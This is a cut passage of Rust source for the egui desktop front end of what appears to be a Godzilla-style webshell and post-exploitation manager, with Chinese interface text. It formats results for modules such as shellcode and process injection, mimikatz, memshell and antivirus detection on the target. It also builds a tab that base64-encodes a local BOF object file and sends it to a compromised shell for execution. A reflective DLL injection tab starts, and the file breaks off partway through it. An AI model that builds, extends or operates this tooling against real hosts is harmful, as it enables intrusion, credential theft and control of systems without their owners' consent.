    out.push_str(if ok {
        "[+] jvm_process · info 完成\n"
    } else {
        "[!] jvm_process · info 失败\n"
    });
    for key in ["runtime", "processId", "autoDetectedJavaPath", "canCreate"] {
        console_kv(&mut out, value, key);
    }
    if let Some(children) = value.get("children").and_then(Value::as_array) {
        if !children.is_empty() {
            if !out.ends_with('\n') {
                out.push('\n');
            }
            out.push_str(&format!("\n[children] ({})\n", children.len()));
            for c in children {
                let id = c
                    .get("isolatedProcessId")
                    .and_then(Value::as_str)
                    .unwrap_or("");
                let pid = c.get("pid").map(value_console_text).unwrap_or_default();
                let main = c.get("mainClass").and_then(Value::as_str).unwrap_or("");
                let state = c.get("state").and_then(Value::as_str).unwrap_or("");
                out.push_str(&format!("  {id}  pid={pid}  {main}  [{state}]\n"));
            }
        }
    }
    if let Some(err) = console_error(value) {
        console_block(&mut out, "[error]", &err);
    }
    console_finish(out)
}

pub fn format_avscan_console(value: &Value) -> String {
    let ok = jbool(value, "success").unwrap_or(false);
    let mut out = String::new();
    out.push_str(if ok {
        "[+] avscan · scan 完成\n"
    } else {
        "[!] avscan · scan 失败\n"
    });
    for key in [
        "os",
        "count",
        "processesScanned",
        "signatureCount",
        "summary",
    ] {
        console_kv(&mut out, value, key);
    }
    if let Some(detected) = value.get("detected").and_then(Value::as_array) {
        if !detected.is_empty() {
            if !out.ends_with('\n') {
                out.push('\n');
            }
            out.push_str(&format!("\n[detected] ({})\n", detected.len()));
            for d in detected {
                let pid = d.get("pid").and_then(Value::as_str).unwrap_or("?");
                let proc = d.get("process").and_then(Value::as_str).unwrap_or("");
                let product = d.get("product").and_then(Value::as_str).unwrap_or("");
                let matched = d.get("match").and_then(Value::as_str).unwrap_or("");
                out.push_str(&format!(
                    "  {pid:<7} {proc:<22} {product}  (match: {matched})\n"
                ));
            }
        }
    }
    if let Some(err) = console_error(value) {
        console_block(&mut out, "[error]", &err);
    }
    console_finish(out)
}

pub fn format_coderunner_console(value: &Value) -> String {
    let ok = jbool(value, "success").unwrap_or(false);
    let mut out = String::new();
    out.push_str(if ok {
        "[+] coderunner 执行成功\n"
    } else {
        "[!] coderunner 执行失败\n"
    });
    for key in ["language", "className", "exitCode"] {
        console_kv(&mut out, value, key);
    }
    let err = console_error(value);
    if let Some(err) = &err {
        console_block(&mut out, "[error]", err);
    }
    if let Some(msg) = jval_str(value, "message") {
        if err.as_deref() != Some(msg.as_str()) {
            console_block(&mut out, "[message]", &msg);
        }
    }
    let output = console_output_text(value);
    if let Some(text) = &output {
        console_block(&mut out, "[output]", text);
    }
    if let Some(result) = jval_str(value, "result") {
        let same = output
            .as_deref()
            .map(|t| t.trim() == result.trim())
            .unwrap_or(false);
        if !same {
            console_block(&mut out, "[result]", &result);
        }
    }
    console_finish(out)
}

pub fn format_portscan_console(value: &Value) -> String {
    let ok = jbool(value, "success").unwrap_or(false);
    let mut out = String::new();
    out.push_str(if ok {
        "[+] portscan · scan 完成\n"
    } else {
        "[!] portscan · scan 失败\n"
    });
    if let Some(hosts) = value.get("hosts").and_then(Value::as_array) {
        let list: Vec<String> = hosts.iter().map(value_console_text).collect();
        if !list.is_empty() {
            out.push_str(&format!("    hosts: {}\n", list.join(", ")));
        }
    }
    for key in ["portCount", "probes", "openCount"] {
        console_kv(&mut out, value, key);
    }
    let err = console_error(value);
    if let Some(err) = &err {
        console_block(&mut out, "[error]", err);
    }
    if let Some(msg) = jval_str(value, "message") {
        if err.as_deref() != Some(msg.as_str()) {
            console_block(&mut out, "[message]", &msg);
        }
    }
    if let Some(results) = value.get("results").and_then(Value::as_array) {
        if !results.is_empty() {
            if !out.ends_with('\n') {
                out.push('\n');
            }
            out.push_str(&format!("\n[open] ({})\n", results.len()));
            for r in results {
                let host = r.get("host").and_then(Value::as_str).unwrap_or("");
                let port = r.get("port").map(value_console_text).unwrap_or_default();
                let latency = r
                    .get("latencyMs")
                    .map(value_console_text)
                    .unwrap_or_default();
                let banner = r.get("banner").and_then(Value::as_str).unwrap_or("");
                if banner.is_empty() {
                    out.push_str(&format!("  {host}:{port}  ({latency} ms)\n"));
                } else {
                    out.push_str(&format!(
                        "  {host}:{port}  ({latency} ms)  banner: {}\n",
                        banner.replace(['\r', '\n'], " ")
                    ));
                }
            }
        }
    }
    console_finish(out)
}

pub fn format_zip_console(value: &Value) -> String {
    let ok = jbool(value, "success").unwrap_or(false);
    let mut out = String::new();
    out.push_str(if ok {
        "[+] zip 执行成功\n"
    } else {
        "[!] zip 执行失败\n"
    });
    for key in ["archive", "archivePath", "destPath", "extracted", "entries"] {
        if value.get(key).map(|v| v.is_array()).unwrap_or(false) {
            continue;
        }
        console_kv(&mut out, value, key);
    }
    if let Some(entries) = value.get("entries").and_then(Value::as_array) {
        if !entries.is_empty() {
            if !out.ends_with('\n') {
                out.push('\n');
            }
            out.push_str(&format!("\n[entries] ({})\n", entries.len()));
            for e in entries {
                let name = e.get("name").and_then(Value::as_str).unwrap_or("");
                let size = e
                    .get("size")
                    .map(value_console_text)
                    .unwrap_or_else(|| "0".to_string());
                out.push_str(&format!("  {size:>10}  {name}\n"));
            }
        }
    }
    if let Some(err) = console_error(value) {
        console_block(&mut out, "[error]", &err);
    }
    console_finish(out)
}

/// Convert a module result JSON object into readable console text (Godzilla-style `console result`).
pub fn format_console_result(kind: &str, value: &Value) -> String {
    match kind {
        "shellcode" | "shellcode_loader" | "jna" | "process_inject" => {
            format_shellcode_console(value)
        }
        "mimikatz" => format_mimikatz_console(value),
        "bof" | "bof_x64" | "bof_x86" => format_bof_console(value),
        "reflective_dll" | "reflective_dll_x64" | "reflective_dll_x86" => {
            format_reflective_console(value)
        }
        "memoryspider" => format_memoryspider_console(value),
        "memshell" => format_memshell_console(value),
        "info" => format_info_console(value),
        "screen" | "screenshot" => format_screen_console(value),
        "classloader" | "class_loader" | "nclassloader" | "jarloader" | "jar_loader" => {
            format_classloader_console(value)
        }
        "jvm_process" => format_jvm_process_console(value),
        "avscan" | "av_scan" => format_avscan_console(value),
        "coderunner" | "code_runner" => format_coderunner_console(value),
        "portscan" | "port_scan" => format_portscan_console(value),
        "zip" => format_zip_console(value),
        "tokenmanager" | "token_manager" => format_tokenmanager_console(value),
        "cmdexec" | "cmd_exec" => format_cmdexec_console(value),
        _ => format_generic_console(value),
    }
}

// ---------------------------------------------------------------------------
// Shared Godzilla-style plugin layout helpers
// ---------------------------------------------------------------------------

pub(crate) fn form_label(ui: &mut Ui, palette: &Palette, text: &str) {
    ui.label(
        RichText::new(text)
            .size(metrics::FONT_SM)
            .color(palette.text_muted),
    );
}

pub(crate) fn form_input(
    ui: &mut Ui,
    value: &mut String,
    width: f32,
    hint: &str,
) -> egui::Response {
    ui.add(
        egui::TextEdit::singleline(value)
            .font(egui::TextStyle::Monospace)
            .desired_width(width)
            .vertical_align(Align::Center)
            .hint_text(hint),
    )
}

pub(crate) fn plugin_form_strip(
    ui: &mut Ui,
    palette: &Palette,
    add_contents: impl FnOnce(&mut Ui),
) {
    Frame::NONE
        .fill(palette.bg_surface)
        .inner_margin(Margin::symmetric(10, 8))
        .show(ui, |ui| {
            let w = ui.available_width();
            if w.is_finite() && w > 0.0 {
                ui.set_min_width(w);
            }
            ui.spacing_mut().item_spacing = Vec2::new(8.0, 6.0);
            add_contents(ui);
        });
    hline(ui, palette);
}

fn dropped_file_path(ui: &Ui) -> Option<String> {
    ui.input(|i| {
        i.raw
            .dropped_files
            .iter()
            .find_map(|f| f.path.as_ref().map(|p| p.display().to_string()))
    })
}

/// Cached header/size badge for a local payload file (auto-invalidated by path only).
pub(crate) fn cached_file_badge(ui: &Ui, path: &str) -> Option<(String, BadgeTone)> {
    let trimmed = path.trim();
    if trimmed.is_empty() {
        return None;
    }
    let key = Id::new(("postex_file_badge", trimmed));
    if let Some(cached) = ui.ctx().data(|d| d.get_temp::<(String, BadgeTone)>(key)) {
        return Some(cached);
    }
    let meta = std::fs::metadata(trimmed).ok()?;
    if !meta.is_file() {
        return None;
    }
    let mut sample = [0u8; 1024];
    let read = std::fs::File::open(trimmed)
        .and_then(|mut f| std::io::Read::read(&mut f, &mut sample))
        .unwrap_or(0);
    let kind = detect_shellcode_input_kind(&sample[..read]);
    let label = match kind {
        "dotnet" => format!(".NET · {}", format_bytes(meta.len())),
        "pe" => format!(
            "{} · {}",
            inspect_pe_header(&sample[..read]),
            format_bytes(meta.len())
        ),
        _ => format!("RAW · {}", format_bytes(meta.len())),
    };
    let tone = if kind == "raw" {
        BadgeTone::Neutral
    } else {
        BadgeTone::Info
    };
    let out = (label, tone);
    ui.ctx().data_mut(|d| d.insert_temp(key, out.clone()));
    Some(out)
}

fn console_status(console: &str, raw: &str) -> Option<(BadgeTone, &'static str)> {
    if raw.trim().is_empty() && console.trim().is_empty() {
        return None;
    }
    let first = console.lines().next().unwrap_or("");
    if first.starts_with("[!]") {
        Some((BadgeTone::Danger, "失败"))
    } else {
        Some((BadgeTone::Success, "成功"))
    }
}

pub(crate) fn console_layout_job(text: &str, palette: &Palette) -> LayoutJob {
    let mut job = LayoutJob::default();
    job.wrap.max_width = f32::INFINITY;
    let font = FontId::monospace(12.0);
    for (idx, line) in text.split('\n').enumerate() {
        if idx > 0 {
            job.append(
                "\n",
                0.0,
                TextFormat {
                    font_id: font.clone(),
                    color: palette.code_fg,
                    ..Default::default()
                },
            );
        }
        let color = if line.starts_with("[+]") {
            palette.success
        } else if line.starts_with("[!]") {
            palette.danger
        } else if line.starts_with('[') {
            palette.accent
        } else if line.starts_with("    ") || line.starts_with("  ") {
            palette.text_muted
        } else {
            palette.code_fg
        };
        job.append(
            line,
            0.0,
            TextFormat {
                font_id: font.clone(),
                color,
                ..Default::default()
            },
        );
    }
    job
}

pub(crate) fn render_title_bar(
    ui: &mut Ui,
    palette: &Palette,
    title: &str,
    badge: Option<(&str, BadgeTone)>,
    right: impl FnOnce(&mut Ui),
) {
    Frame::NONE
        .fill(palette.bg_surface)
        .inner_margin(Margin::symmetric(10, 4))
        .show(ui, |ui| {
            let w = ui.available_width();
            if w.is_finite() && w > 0.0 {
                ui.set_min_width(w);
            }
            ui.set_min_height((metrics::SUB_BAR_H - 8.0).max(16.0));
            ui.horizontal(|ui| {
                ui.spacing_mut().item_spacing = Vec2::new(6.0, 0.0);
                ui.label(
                    RichText::new(title)
                        .font(semibold_font_for(ui, metrics::FONT_SM))
                        .color(palette.text_primary),
                );
                if let Some((text, tone)) = badge {
                    status_badge(ui, palette, text, tone);
                }
                ui.with_layout(Layout::right_to_left(Align::Center), right);
            });
        });
}

/// Godzilla-style `console result` pane: readable console text by default, raw JSON on toggle.
#[allow(clippy::too_many_arguments)]
pub(crate) fn render_console_pane(
    ui: &mut Ui,
    palette: &Palette,
    state: &mut DesktopAppState,
    id_salt: &str,
    loading: bool,
    task_id: Option<&str>,
    elapsed_ms: Option<u64>,
    extra_meta: Option<&str>,
    height: f32,
    console: &mut String,
    raw: &mut String,
    show_raw: &mut bool,
    error: &mut Option<String>,
) {
    let start_top = ui.cursor().top();
    if let Some(err) = error.clone() {
        if error_banner(ui, palette, &err) {
            *error = None;
        }
        ui.add_space(4.0);
    }
    let used = (ui.cursor().top() - start_top).max(0.0);
    let box_h = (height - used).max(120.0);
    wb_bordered_panel_frame(palette, palette.code_bg)
        .inner_margin(Margin::ZERO)
        .show(ui, |ui| {
            let w = ui.available_width();
            if w.is_finite() && w > 0.0 {
                ui.set_min_width(w);
            }
            ui.spacing_mut().item_spacing = Vec2::ZERO;
            Frame::NONE
                .fill(palette.bg_surface)
                .inner_margin(Margin::symmetric(10, 4))
                .show(ui, |ui| {
                    let hdr_w = ui.available_width();
                    if hdr_w.is_finite() && hdr_w > 0.0 {
                        ui.set_min_width(hdr_w);
                    }
                    ui.set_min_height((metrics::SUB_BAR_H - 8.0).max(16.0));
                    ui.horizontal(|ui| {
                        ui.spacing_mut().item_spacing = Vec2::new(6.0, 0.0);
                        ui.label(
                            RichText::new("console result")
                                .font(semibold_font_for(ui, metrics::FONT_SM))
                                .color(palette.text_primary),
                        );
                        if loading {
                            ui.spinner();
                            ui.label(
                                RichText::new("执行中...")
                                    .size(metrics::FONT_SM)
                                    .color(palette.text_muted),
                            );
                        } else if let Some((tone, label)) = console_status(console, raw) {
                            status_badge(ui, palette, label, tone);
                        }
                        if let Some(ms) = elapsed_ms {
                            ui.label(
                                RichText::new(format!("{ms} ms"))
                                    .monospace()
                                    .size(metrics::FONT_SM)
                                    .color(palette.text_muted),
                            );
                        }
                        if let Some(meta) = extra_meta.filter(|m| !m.trim().is_empty()) {
                            ui.label(
                                RichText::new(meta)
                                    .size(metrics::FONT_SM)
                                    .color(palette.text_muted),
                            );
                        }
                        if let Some(tid) = task_id {
                            let short_tid = truncate_middle(tid, 10);
                            if secondary_button(ui, palette, &format!("查看任务 ({short_tid})"))
                                .on_hover_text(tid)
                                .clicked()
                            {
                                state.emit_event(UiEvent::OpenTasksDrawer {
                                    tab: TasksDrawerTab::Tasks,
                                });
                            }
                        }
                        ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                            ui.spacing_mut().item_spacing = Vec2::new(6.0, 0.0);
                            if !console.is_empty() || !raw.is_empty() {
                                if secondary_button(ui, palette, "清空").clicked() {
                                    console.clear();
                                    raw.clear();
                                    *show_raw = false;
                                }
                                if secondary_button(ui, palette, "复制").clicked() {
                                    let text = if *show_raw && !raw.is_empty() {
                                        raw.as_str()
                                    } else {
                                        console.as_str()
                                    };
                                    if !text.is_empty() {
                                        copy_to_clipboard(ui.ctx(), text);
                                        state.toast_info("结果已复制到剪贴板");
                                    }
                                }
                                if !raw.is_empty()
                                    && secondary_button(
                                        ui,
                                        palette,
                                        if *show_raw {
                                            "控制台"
                                        } else {
                                            "原始 JSON"
                                        },
                                    )
                                    .clicked()
                                {
                                    *show_raw = !*show_raw;
                                }
                            }
                            if *show_raw
                                && !raw.is_empty()
                                && secondary_button(ui, palette, "格式化 JSON").clicked()
                                && format_json_value_in_place(raw, error)
                            {
                                state.toast_info("结果 JSON 已格式化");
                            }
                        });
                    });
                });
            hline(ui, palette);
            Frame::NONE
                .fill(palette.code_bg)
                .inner_margin(Margin::symmetric(10, 8))
                .show(ui, |ui| {
                    let inner_h = (box_h - 44.0).max(48.0);
                    let avail_w = ui.available_width();
                    let body_w = if avail_w.is_finite() {
                        avail_w.max(1.0)
                    } else {
                        320.0
                    };
                    ui.set_min_width(body_w);
                    if *show_raw && !raw.is_empty() {
                        egui::ScrollArea::both()
                            .id_salt(id_salt)
                            .min_scrolled_height(inner_h)
                            .max_height(inner_h)
                            .auto_shrink([false, false])
                            .show(ui, |ui| {
                                ui.add(
                                    egui::TextEdit::multiline(raw)
                                        .font(egui::TextStyle::Monospace)
                                        .text_color(palette.code_fg)
                                        .frame(false)
                                        .desired_width(f32::INFINITY),
                                );
                            });
                    } else if !console.trim().is_empty() {
                        let job = console_layout_job(console, palette);
                        egui::ScrollArea::both()
                            .id_salt(id_salt)
                            .min_scrolled_height(inner_h)
                            .max_height(inner_h)
                            .auto_shrink([false, false])
                            .show(ui, |ui| {
                                ui.add(egui::Label::new(job).selectable(true).extend());
                            });
                    } else {
                        ui.allocate_ui_with_layout(
                            Vec2::new(body_w, inner_h),
                            Layout::top_down(Align::Center),
                            |ui| {
                                ui.set_min_height(inner_h);
                                let pad = ((inner_h - 46.0) * 0.5).max(8.0);
                                ui.add_space(pad);
                                if loading {
                                    ui.spinner();
                                    ui.add_space(6.0);
                                    ui.label(
                                        RichText::new("正在执行请求，等待返回...")
                                            .size(metrics::FONT_SM)
                                            .color(palette.text_muted),
                                    );
                                } else {
                                    paint_icon(ui, IconKind::Terminal, 22.0, palette.text_muted);
                                    ui.add_space(6.0);
                                    ui.label(
                                        RichText::new("等待执行，结果将在此显示")
                                            .size(metrics::FONT_SM)
                                            .color(palette.text_muted),
                                    );
                                }
                            },
                        );
                    }
                });
        });
}

fn payload_text_badge(text: &str) -> Option<(String, BadgeTone)> {
    let trimmed = text.trim();
    if trimmed.is_empty() {
        return None;
    }
    if looks_like_shellcode_hex(trimmed) {
        return Some(("Hex".to_string(), BadgeTone::Success));
    }
    let compact: String = trimmed.chars().filter(|c| !c.is_whitespace()).collect();
    let prefix: String = compact.chars().take(2048).collect();
    let decode_len = prefix.len() - (prefix.len() % 4);
    if decode_len == 0 {
        return Some(("Base64".to_string(), BadgeTone::Info));
    }
    match base64::engine::general_purpose::STANDARD.decode(&prefix.as_bytes()[..decode_len]) {
        Ok(bytes) => {
            let kind = detect_shellcode_input_kind(&bytes[..bytes.len().min(1024)]);
            let label = match kind {
                "pe" => "Base64 · PE",
                "dotnet" => "Base64 · .NET",
                _ => "Base64",
            };
            Some((label.to_string(), BadgeTone::Info))
        }
        Err(_) => Some(("格式未知".to_string(), BadgeTone::Warning)),
    }
}

// ---------------------------------------------------------------------------
// 1. BofLoaderTab
// ---------------------------------------------------------------------------

#[allow(clippy::too_many_arguments)]
pub(crate) fn render_code_editor_panel(
    ui: &mut Ui,
    palette: &Palette,
    id_salt: &str,
    title: &str,
    badge: Option<(&str, BadgeTone)>,
    height: f32,
    text: &mut String,
    hint: &str,
    right: impl FnOnce(&mut Ui),
) {
    let box_h = height.max(96.0);
    wb_bordered_panel_frame(palette, palette.code_bg)
        .inner_margin(Margin::ZERO)
        .show(ui, |ui| {
            let w = ui.available_width();
            if w.is_finite() && w > 0.0 {
                ui.set_min_width(w);
            }
            ui.spacing_mut().item_spacing = Vec2::ZERO;
            render_title_bar(ui, palette, title, badge, right);
            hline(ui, palette);
            Frame::NONE
                .fill(palette.code_bg)
                .inner_margin(Margin::symmetric(10, 8))
                .show(ui, |ui| {
                    let inner_h = (box_h - 44.0).max(48.0);
                    let avail_w = ui.available_width();
                    if avail_w.is_finite() && avail_w > 0.0 {
                        ui.set_min_width(avail_w);
                    }
                    egui::ScrollArea::both()
                        .id_salt(id_salt)
                        .min_scrolled_height(inner_h)
                        .max_height(inner_h)
                        .auto_shrink([false, false])
                        .show(ui, |ui| {
                            ui.add(
                                egui::TextEdit::multiline(text)
                                    .font(egui::TextStyle::Monospace)
                                    .text_color(palette.code_fg)
                                    .frame(false)
                                    .desired_width(f32::INFINITY)
                                    .hint_text(hint),
                            );
                        });
                });
        });
}

struct BofState {
    arch: String,
    local_path: String,
    file_size: Option<u64>,
    inspected_header: Option<Vec<u8>>,
    method: String,
    entry: String,
    args_str: String,
    extra_json: String,
    output: String,
    console: String,
    show_raw: bool,
    last_task_id: Option<String>,
    last_elapsed_ms: Option<u64>,
    last_meta: Option<String>,
    error: Option<String>,
    started_at: Option<Instant>,
    pending: Option<PendingResult<Value>>,
}

impl Default for BofState {
    fn default() -> Self {
        Self {
            arch: "bof_x64".to_string(),
            local_path: String::new(),
            file_size: None,
            inspected_header: None,
            method: "execute".to_string(),
            entry: "go".to_string(),
            args_str: String::new(),
            extra_json: "{}".to_string(),
            output: String::new(),
            console: String::new(),
            show_raw: false,
            last_task_id: None,
            last_elapsed_ms: None,
            last_meta: None,
            error: None,
            started_at: None,
            pending: None,
        }
    }
}

fn load_bof_file(st: &mut BofState, path: &str) {
    let path = path.trim();
    if path.is_empty() {
        return;
    }
    match std::fs::read(path) {
        Ok(bytes) => {
            st.file_size = Some(bytes.len() as u64);
            let hdr = take_header_sample(&bytes);
            if let (_, Some(detected_arch)) = coff_inspect_tone(&hdr, &st.arch) {
                st.arch = if detected_arch == "x86" {
                    "bof_x86".to_string()
                } else {
                    "bof_x64".to_string()
                };
            }
            st.inspected_header = Some(hdr);
            st.error = None;
        }
        Err(e) => {
            st.file_size = std::fs::metadata(path).ok().map(|m| m.len());
            st.inspected_header = None;
            st.error = Some(format!("读取失败: {e}"));
        }
    }
    st.local_path = path.to_string();
}

pub fn render_bof(ui: &mut Ui, shell_id: &str, state: &mut DesktopAppState) {
    let palette = state.palette();
    let backend = state.backend.clone();
    let _ = take_tab_refresh(state, shell_id, WorkbenchTab::BofLoader);

    let mut run_bof = false;
    let mut do_cancel = false;
    let mut toast_err: Option<String> = None;
    let mut online_ms: Option<u64> = None;
    let mut mark_online = false;

    {
        let st = state.workbench_store.get_or_default::<BofState>(shell_id);
        if let Some(res) = PendingResult::poll_slot(&mut st.pending) {
            let ms = st
                .started_at
                .take()
                .map(|t| (t.elapsed().as_millis() as u64).max(1));
            st.last_elapsed_ms = ms;
            match res {
                Ok(v) => {
                    mark_online = true;
                    if ms.is_some() {
                        online_ms = ms;
                    }
                    st.error = None;
                    st.last_task_id = extract_task_id(&v);
                    st.output = pretty_json(&v);
                    st.console = format_console_result("bof", &v);
                    st.show_raw = false;
                }
                Err(e) => {
                    let msg = format!("BOF 执行失败: {e}");
                    st.error = Some(msg.clone());
                    toast_err = Some(msg);
                }
            }
        }
    }

    if mark_online {
        state.mark_shell_online(shell_id, None, online_ms);
    }

    if let Some(err) = toast_err {
        state.toast_error(err.clone());
        state.push_log(LogLevel::Error, format!("[{shell_id}] {err}"));
    }

    let (loading_now, has_file_now) = {
        let st = state.workbench_store.get_or_default::<BofState>(shell_id);
        (
            st.pending.is_some(),
            !st.local_path.trim().is_empty() && st.file_size != Some(0),
        )
    };
    if !loading_now
        && has_file_now
        && ui.input_mut(|i| i.consume_key(Modifiers::COMMAND, Key::Enter))
    {
        run_bof = true;
    }

    workbench_toolbar(ui, &palette, |ui| {
        let st = state.workbench_store.get_or_default::<BofState>(shell_id);
        let loading = st.pending.is_some();
        let has_file = !st.local_path.trim().is_empty() && st.file_size != Some(0);
        ui.horizontal(|ui| {
            if underline_tab(ui, &palette, "bof_x64", st.arch == "bof_x64").clicked() {
                st.arch = "bof_x64".to_string();
            }
            if underline_tab(ui, &palette, "bof_x86", st.arch == "bof_x86").clicked() {
                st.arch = "bof_x86".to_string();
            }
            ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                let run_resp = ui
                    .add_enabled_ui(has_file && !loading, |ui| {
                        primary_button(ui, &palette, "执行 (Ctrl+Enter)")
                    })
                    .inner
                    .on_hover_text("加载并执行 BOF (Ctrl+Enter)")
                    .on_disabled_hover_text(if !has_file {
                        "请先选择本地 .o / .exe 文件"
                    } else {
                        "正在执行 BOF..."
                    });
                if run_resp.clicked() {
                    run_bof = true;
                }
                if loading {
                    if secondary_button(ui, &palette, "取消").clicked() {
                        do_cancel = true;
                    }
                    ui.spinner();
                }
            });
        });
    });

    if do_cancel {
        let st = state.workbench_store.get_or_default::<BofState>(shell_id);
        st.pending = None;
        st.started_at = None;
        state.toast_info("已取消等待当前 BOF 请求");
    }

    ui.spacing_mut().item_spacing = Vec2::ZERO;
    let shell_runtime = state.find_shell(shell_id).map(|s| s.runtime);
    render_native_runtime_warning_strip(ui, &palette, shell_runtime);

    {
        let st = state.workbench_store.get_or_default::<BofState>(shell_id);
        let mut picked_new: Option<String> = None;
        let mut validate_now = false;
        plugin_form_strip(ui, &palette, |ui| {
            ui.horizontal_wrapped(|ui| {
                form_label(ui, &palette, "BOF 文件:");
                form_input(
                    ui,
                    &mut st.local_path,
                    330.0,
                    "选择或输入本地 .o / .obj 文件路径",
                );
                if secondary_button(ui, &palette, "选择本地 .o 文件").clicked() {
                    if let Some(p) = rfd::FileDialog::new()
                        .add_filter("COFF BOF", &["o", "obj", "bin"])
                        .pick_file()
                    {
                        picked_new = Some(p.display().to_string());
                    }
                }
                if ui
                    .add_enabled_ui(!st.local_path.trim().is_empty(), |ui| {
                        secondary_button(ui, &palette, "校验魔数")
                    })
                    .inner
                    .clicked()
                {
                    validate_now = true;
                }
                if st.local_path.trim().is_empty() {
                    status_badge(ui, &palette, "未选择文件", BadgeTone::Neutral);
                }
                if let Some(sz) = st.file_size {
                    ui.label(
                        RichText::new(format_bytes(sz))
                            .monospace()
                            .size(metrics::FONT_SM)
                            .color(palette.text_muted),
                    );
                }
            });
            if let Some(hdr) = st.inspected_header.as_deref() {
                let label = inspect_coff_header(hdr);
                let (tone, mismatch) = coff_inspect_tone(hdr, &st.arch);
                ui.horizontal_wrapped(|ui| {
                    status_badge(ui, &palette, label, tone);
                    if let Some(target) = mismatch {
                        if secondary_button(ui, &palette, &format!("切换为 {target}")).clicked()
                        {
                            st.arch = if target == "x86" {
                                "bof_x86".to_string()
                            } else {
                                "bof_x64".to_string()
                            };
                        }
                    }
                });
            }
            ui.horizontal_wrapped(|ui| {
                form_label(ui, &palette, "调用方法:");
                form_input(ui, &mut st.method, 110.0, "execute");
                form_label(ui, &palette, "入口函数:");
                form_input(ui, &mut st.entry, 150.0, "go");
                form_label(ui, &palette, "参数串:");
                form_input(ui, &mut st.args_str, 240.0, "可选命令行/参数串");
            });
        });
        if let Some(path) = picked_new {
            load_bof_file(st, &path);
        } else if validate_now {
            let path = st.local_path.clone();
            load_bof_file(st, &path);
        }
    }

    Frame::NONE
        .inner_margin(Margin::symmetric(10, 8))
        .show(ui, |ui| {
            let avail_h = ui.available_height().max(260.0);
            let params_h = ((avail_h - 8.0) * 0.34).max(120.0);
            let console_h = (avail_h - params_h - 8.0).max(140.0);
            {
                let st = state.workbench_store.get_or_default::<BofState>(shell_id);
                let mut extra_json = std::mem::take(&mut st.extra_json);
                let mut format_err = st.error.take();
                let mut format_clicked = false;
                render_code_editor_panel(
                    ui,
                    &palette,
                    &format!("bof_params_{shell_id}"),
                    "params (JSON)",
                    None,
                    params_h,
                    &mut extra_json,
                    "{\n  \"key\": \"value\"\n}",
                    |ui| {
                        if secondary_button(ui, &palette, "格式化 JSON").clicked() {
                            format_clicked = true;
                        }
                    },
                );
                if format_clicked {
                    format_json_value_in_place(&mut extra_json, &mut format_err);
                }
                let st = state.workbench_store.get_or_default::<BofState>(shell_id);
                st.extra_json = extra_json;
                if format_err.is_some() {
                    st.error = format_err;
                }
            }
            ui.add_space(8.0);
            let (loading, tid, elapsed, meta, mut console, mut raw, mut show_raw, mut err) = {
                let st = state.workbench_store.get_or_default::<BofState>(shell_id);
                (
                    st.pending.is_some(),
                    st.last_task_id.clone(),
                    st.last_elapsed_ms,
                    st.last_meta.clone(),
                    std::mem::take(&mut st.console),
                    std::mem::take(&mut st.output),
                    st.show_raw,
                    st.error.take(),
                )
            };
            render_console_pane(
                ui,
                &palette,
                state,
                &format!("bof_out_{shell_id}"),
                loading,
                tid.as_deref(),
                elapsed,
                meta.as_deref(),
                console_h,
                &mut console,
                &mut raw,
                &mut show_raw,
                &mut err,
            );
            let st = state.workbench_store.get_or_default::<BofState>(shell_id);
            st.console = console;
            st.output = raw;
            st.show_raw = show_raw;
            st.error = err;
        });

    if run_bof {
        let st = state.workbench_store.get_or_default::<BofState>(shell_id);
        let path = if !st.local_path.is_empty() {
            Some(PathBuf::from(st.local_path.trim()))
        } else {
            None
        };
        match (path, parse_json_object(&st.extra_json)) {
            (Some(p), Ok(Value::Object(mut extra_map))) => match std::fs::read(&p) {
                Ok(bytes) => {
                    st.file_size = Some(bytes.len() as u64);
                    st.inspected_header = Some(take_header_sample(&bytes));
                    let b64 = base64::engine::general_purpose::STANDARD.encode(&bytes);
                    extra_map.insert("bofBytes".into(), Value::String(b64.clone()));
                    extra_map.insert("bytes".into(), Value::String(b64));
                    extra_map.insert("entry".into(), Value::String(st.entry.trim().to_string()));
                    if !st.args_str.trim().is_empty() {
                        extra_map
                            .insert("args".into(), Value::String(st.args_str.trim().to_string()));
                    }
                    st.error = None;
                    st.last_meta = Some(format!("{} · {}", st.arch, st.entry.trim()));
                    st.started_at = Some(Instant::now());
                    st.pending = Some(backend.invoke_module(
                        shell_id,
                        st.arch.clone(),
                        build_module_params(&st.method, Value::Object(extra_map)),
                    ));
                }
                Err(e) => st.error = Some(format!("读取 BOF 文件失败: {e}")),
            },
            (None, _) => st.error = Some("请选择本地 .o / .obj 文件".to_string()),
            (_, Err(e)) => st.error = Some(e),
            _ => {}
        }
    }
}

// ---------------------------------------------------------------------------
// 2. ReflectiveDllTab
// ---------------------------------------------------------------------------

struct ReflectiveDllState {
    arch: String,
    local_path: String,
    file_size: Option<u64>,
    inspected_header: Option<Vec<u8>>,
    method: String,
    pid: u32,
    export_fn: String,
    args_str: String,
    output: String,
    console: String,
    show_raw: bool,
    last_task_id: Option<String>,
    last_elapsed_ms: Option<u64>,
    last_meta: Option<String>,
    error: Option<String>,
    started_at: Option<Instant>,
    pending: Option<PendingResult<Value>>,
}

impl Default for ReflectiveDllState {
    fn default() -> Self {
        Self {
            arch: "reflective_dll_x64".to_string(),
            local_path: String::new(),
            file_size: None,
            inspected_header: None,
            method: "inject".to_string(),
            pid: 0,
            export_fn: "ReflectiveLoader".to_string(),
            args_str: String::new(),
            output: String::new(),
            console: String::new(),
            show_raw: false,
            last_task_id: None,
            last_elapsed_ms: None,
            last_meta: None,
            error: None,
            started_at: None,
            pending: None,
        }
    }
}

fn load_dll_file(st: &mut ReflectiveDllState, path: &str) {
    let path = path.trim();
    if path.is_empty() {
        return;
    }
    match std::fs::read(path) {
        Ok(bytes) => {
            st.file_size = Some(bytes.len() as u64);
            let hdr = take_header_sample(&bytes);
            if let (_, Some(detected_arch)) = pe_inspect_tone(&hdr, &st.arch) {
                st.arch = if detected_arch == "x86" {
                    "reflective_dll_x86".to_string()
                } else {
                    "reflective_dll_x64".to_string()
                };
            }
            st.inspected_header = Some(hdr);
            st.error = None;
        }
        Err(e) => {
            st.file_size = std::fs::metadata(path).ok().map(|m| m.len());
            st.inspected_header = None;
            st.error = Some(format!("读取失败: {e}"));
        }
    }
    st.local_path = path.to_string();
}

pub fn render_reflective_dll(ui: &mut Ui, shell_id: &str, state: &mut DesktopAppState) {
    let palette = state.palette();
    let backend = state.backend.clone();
    let _ = take_tab_refresh(state, shell_id, WorkbenchTab::ReflectiveDll);

    let mut do_inject = false;
    let mut do_cancel = false;
    let mut toast_err: Option<String> = None;
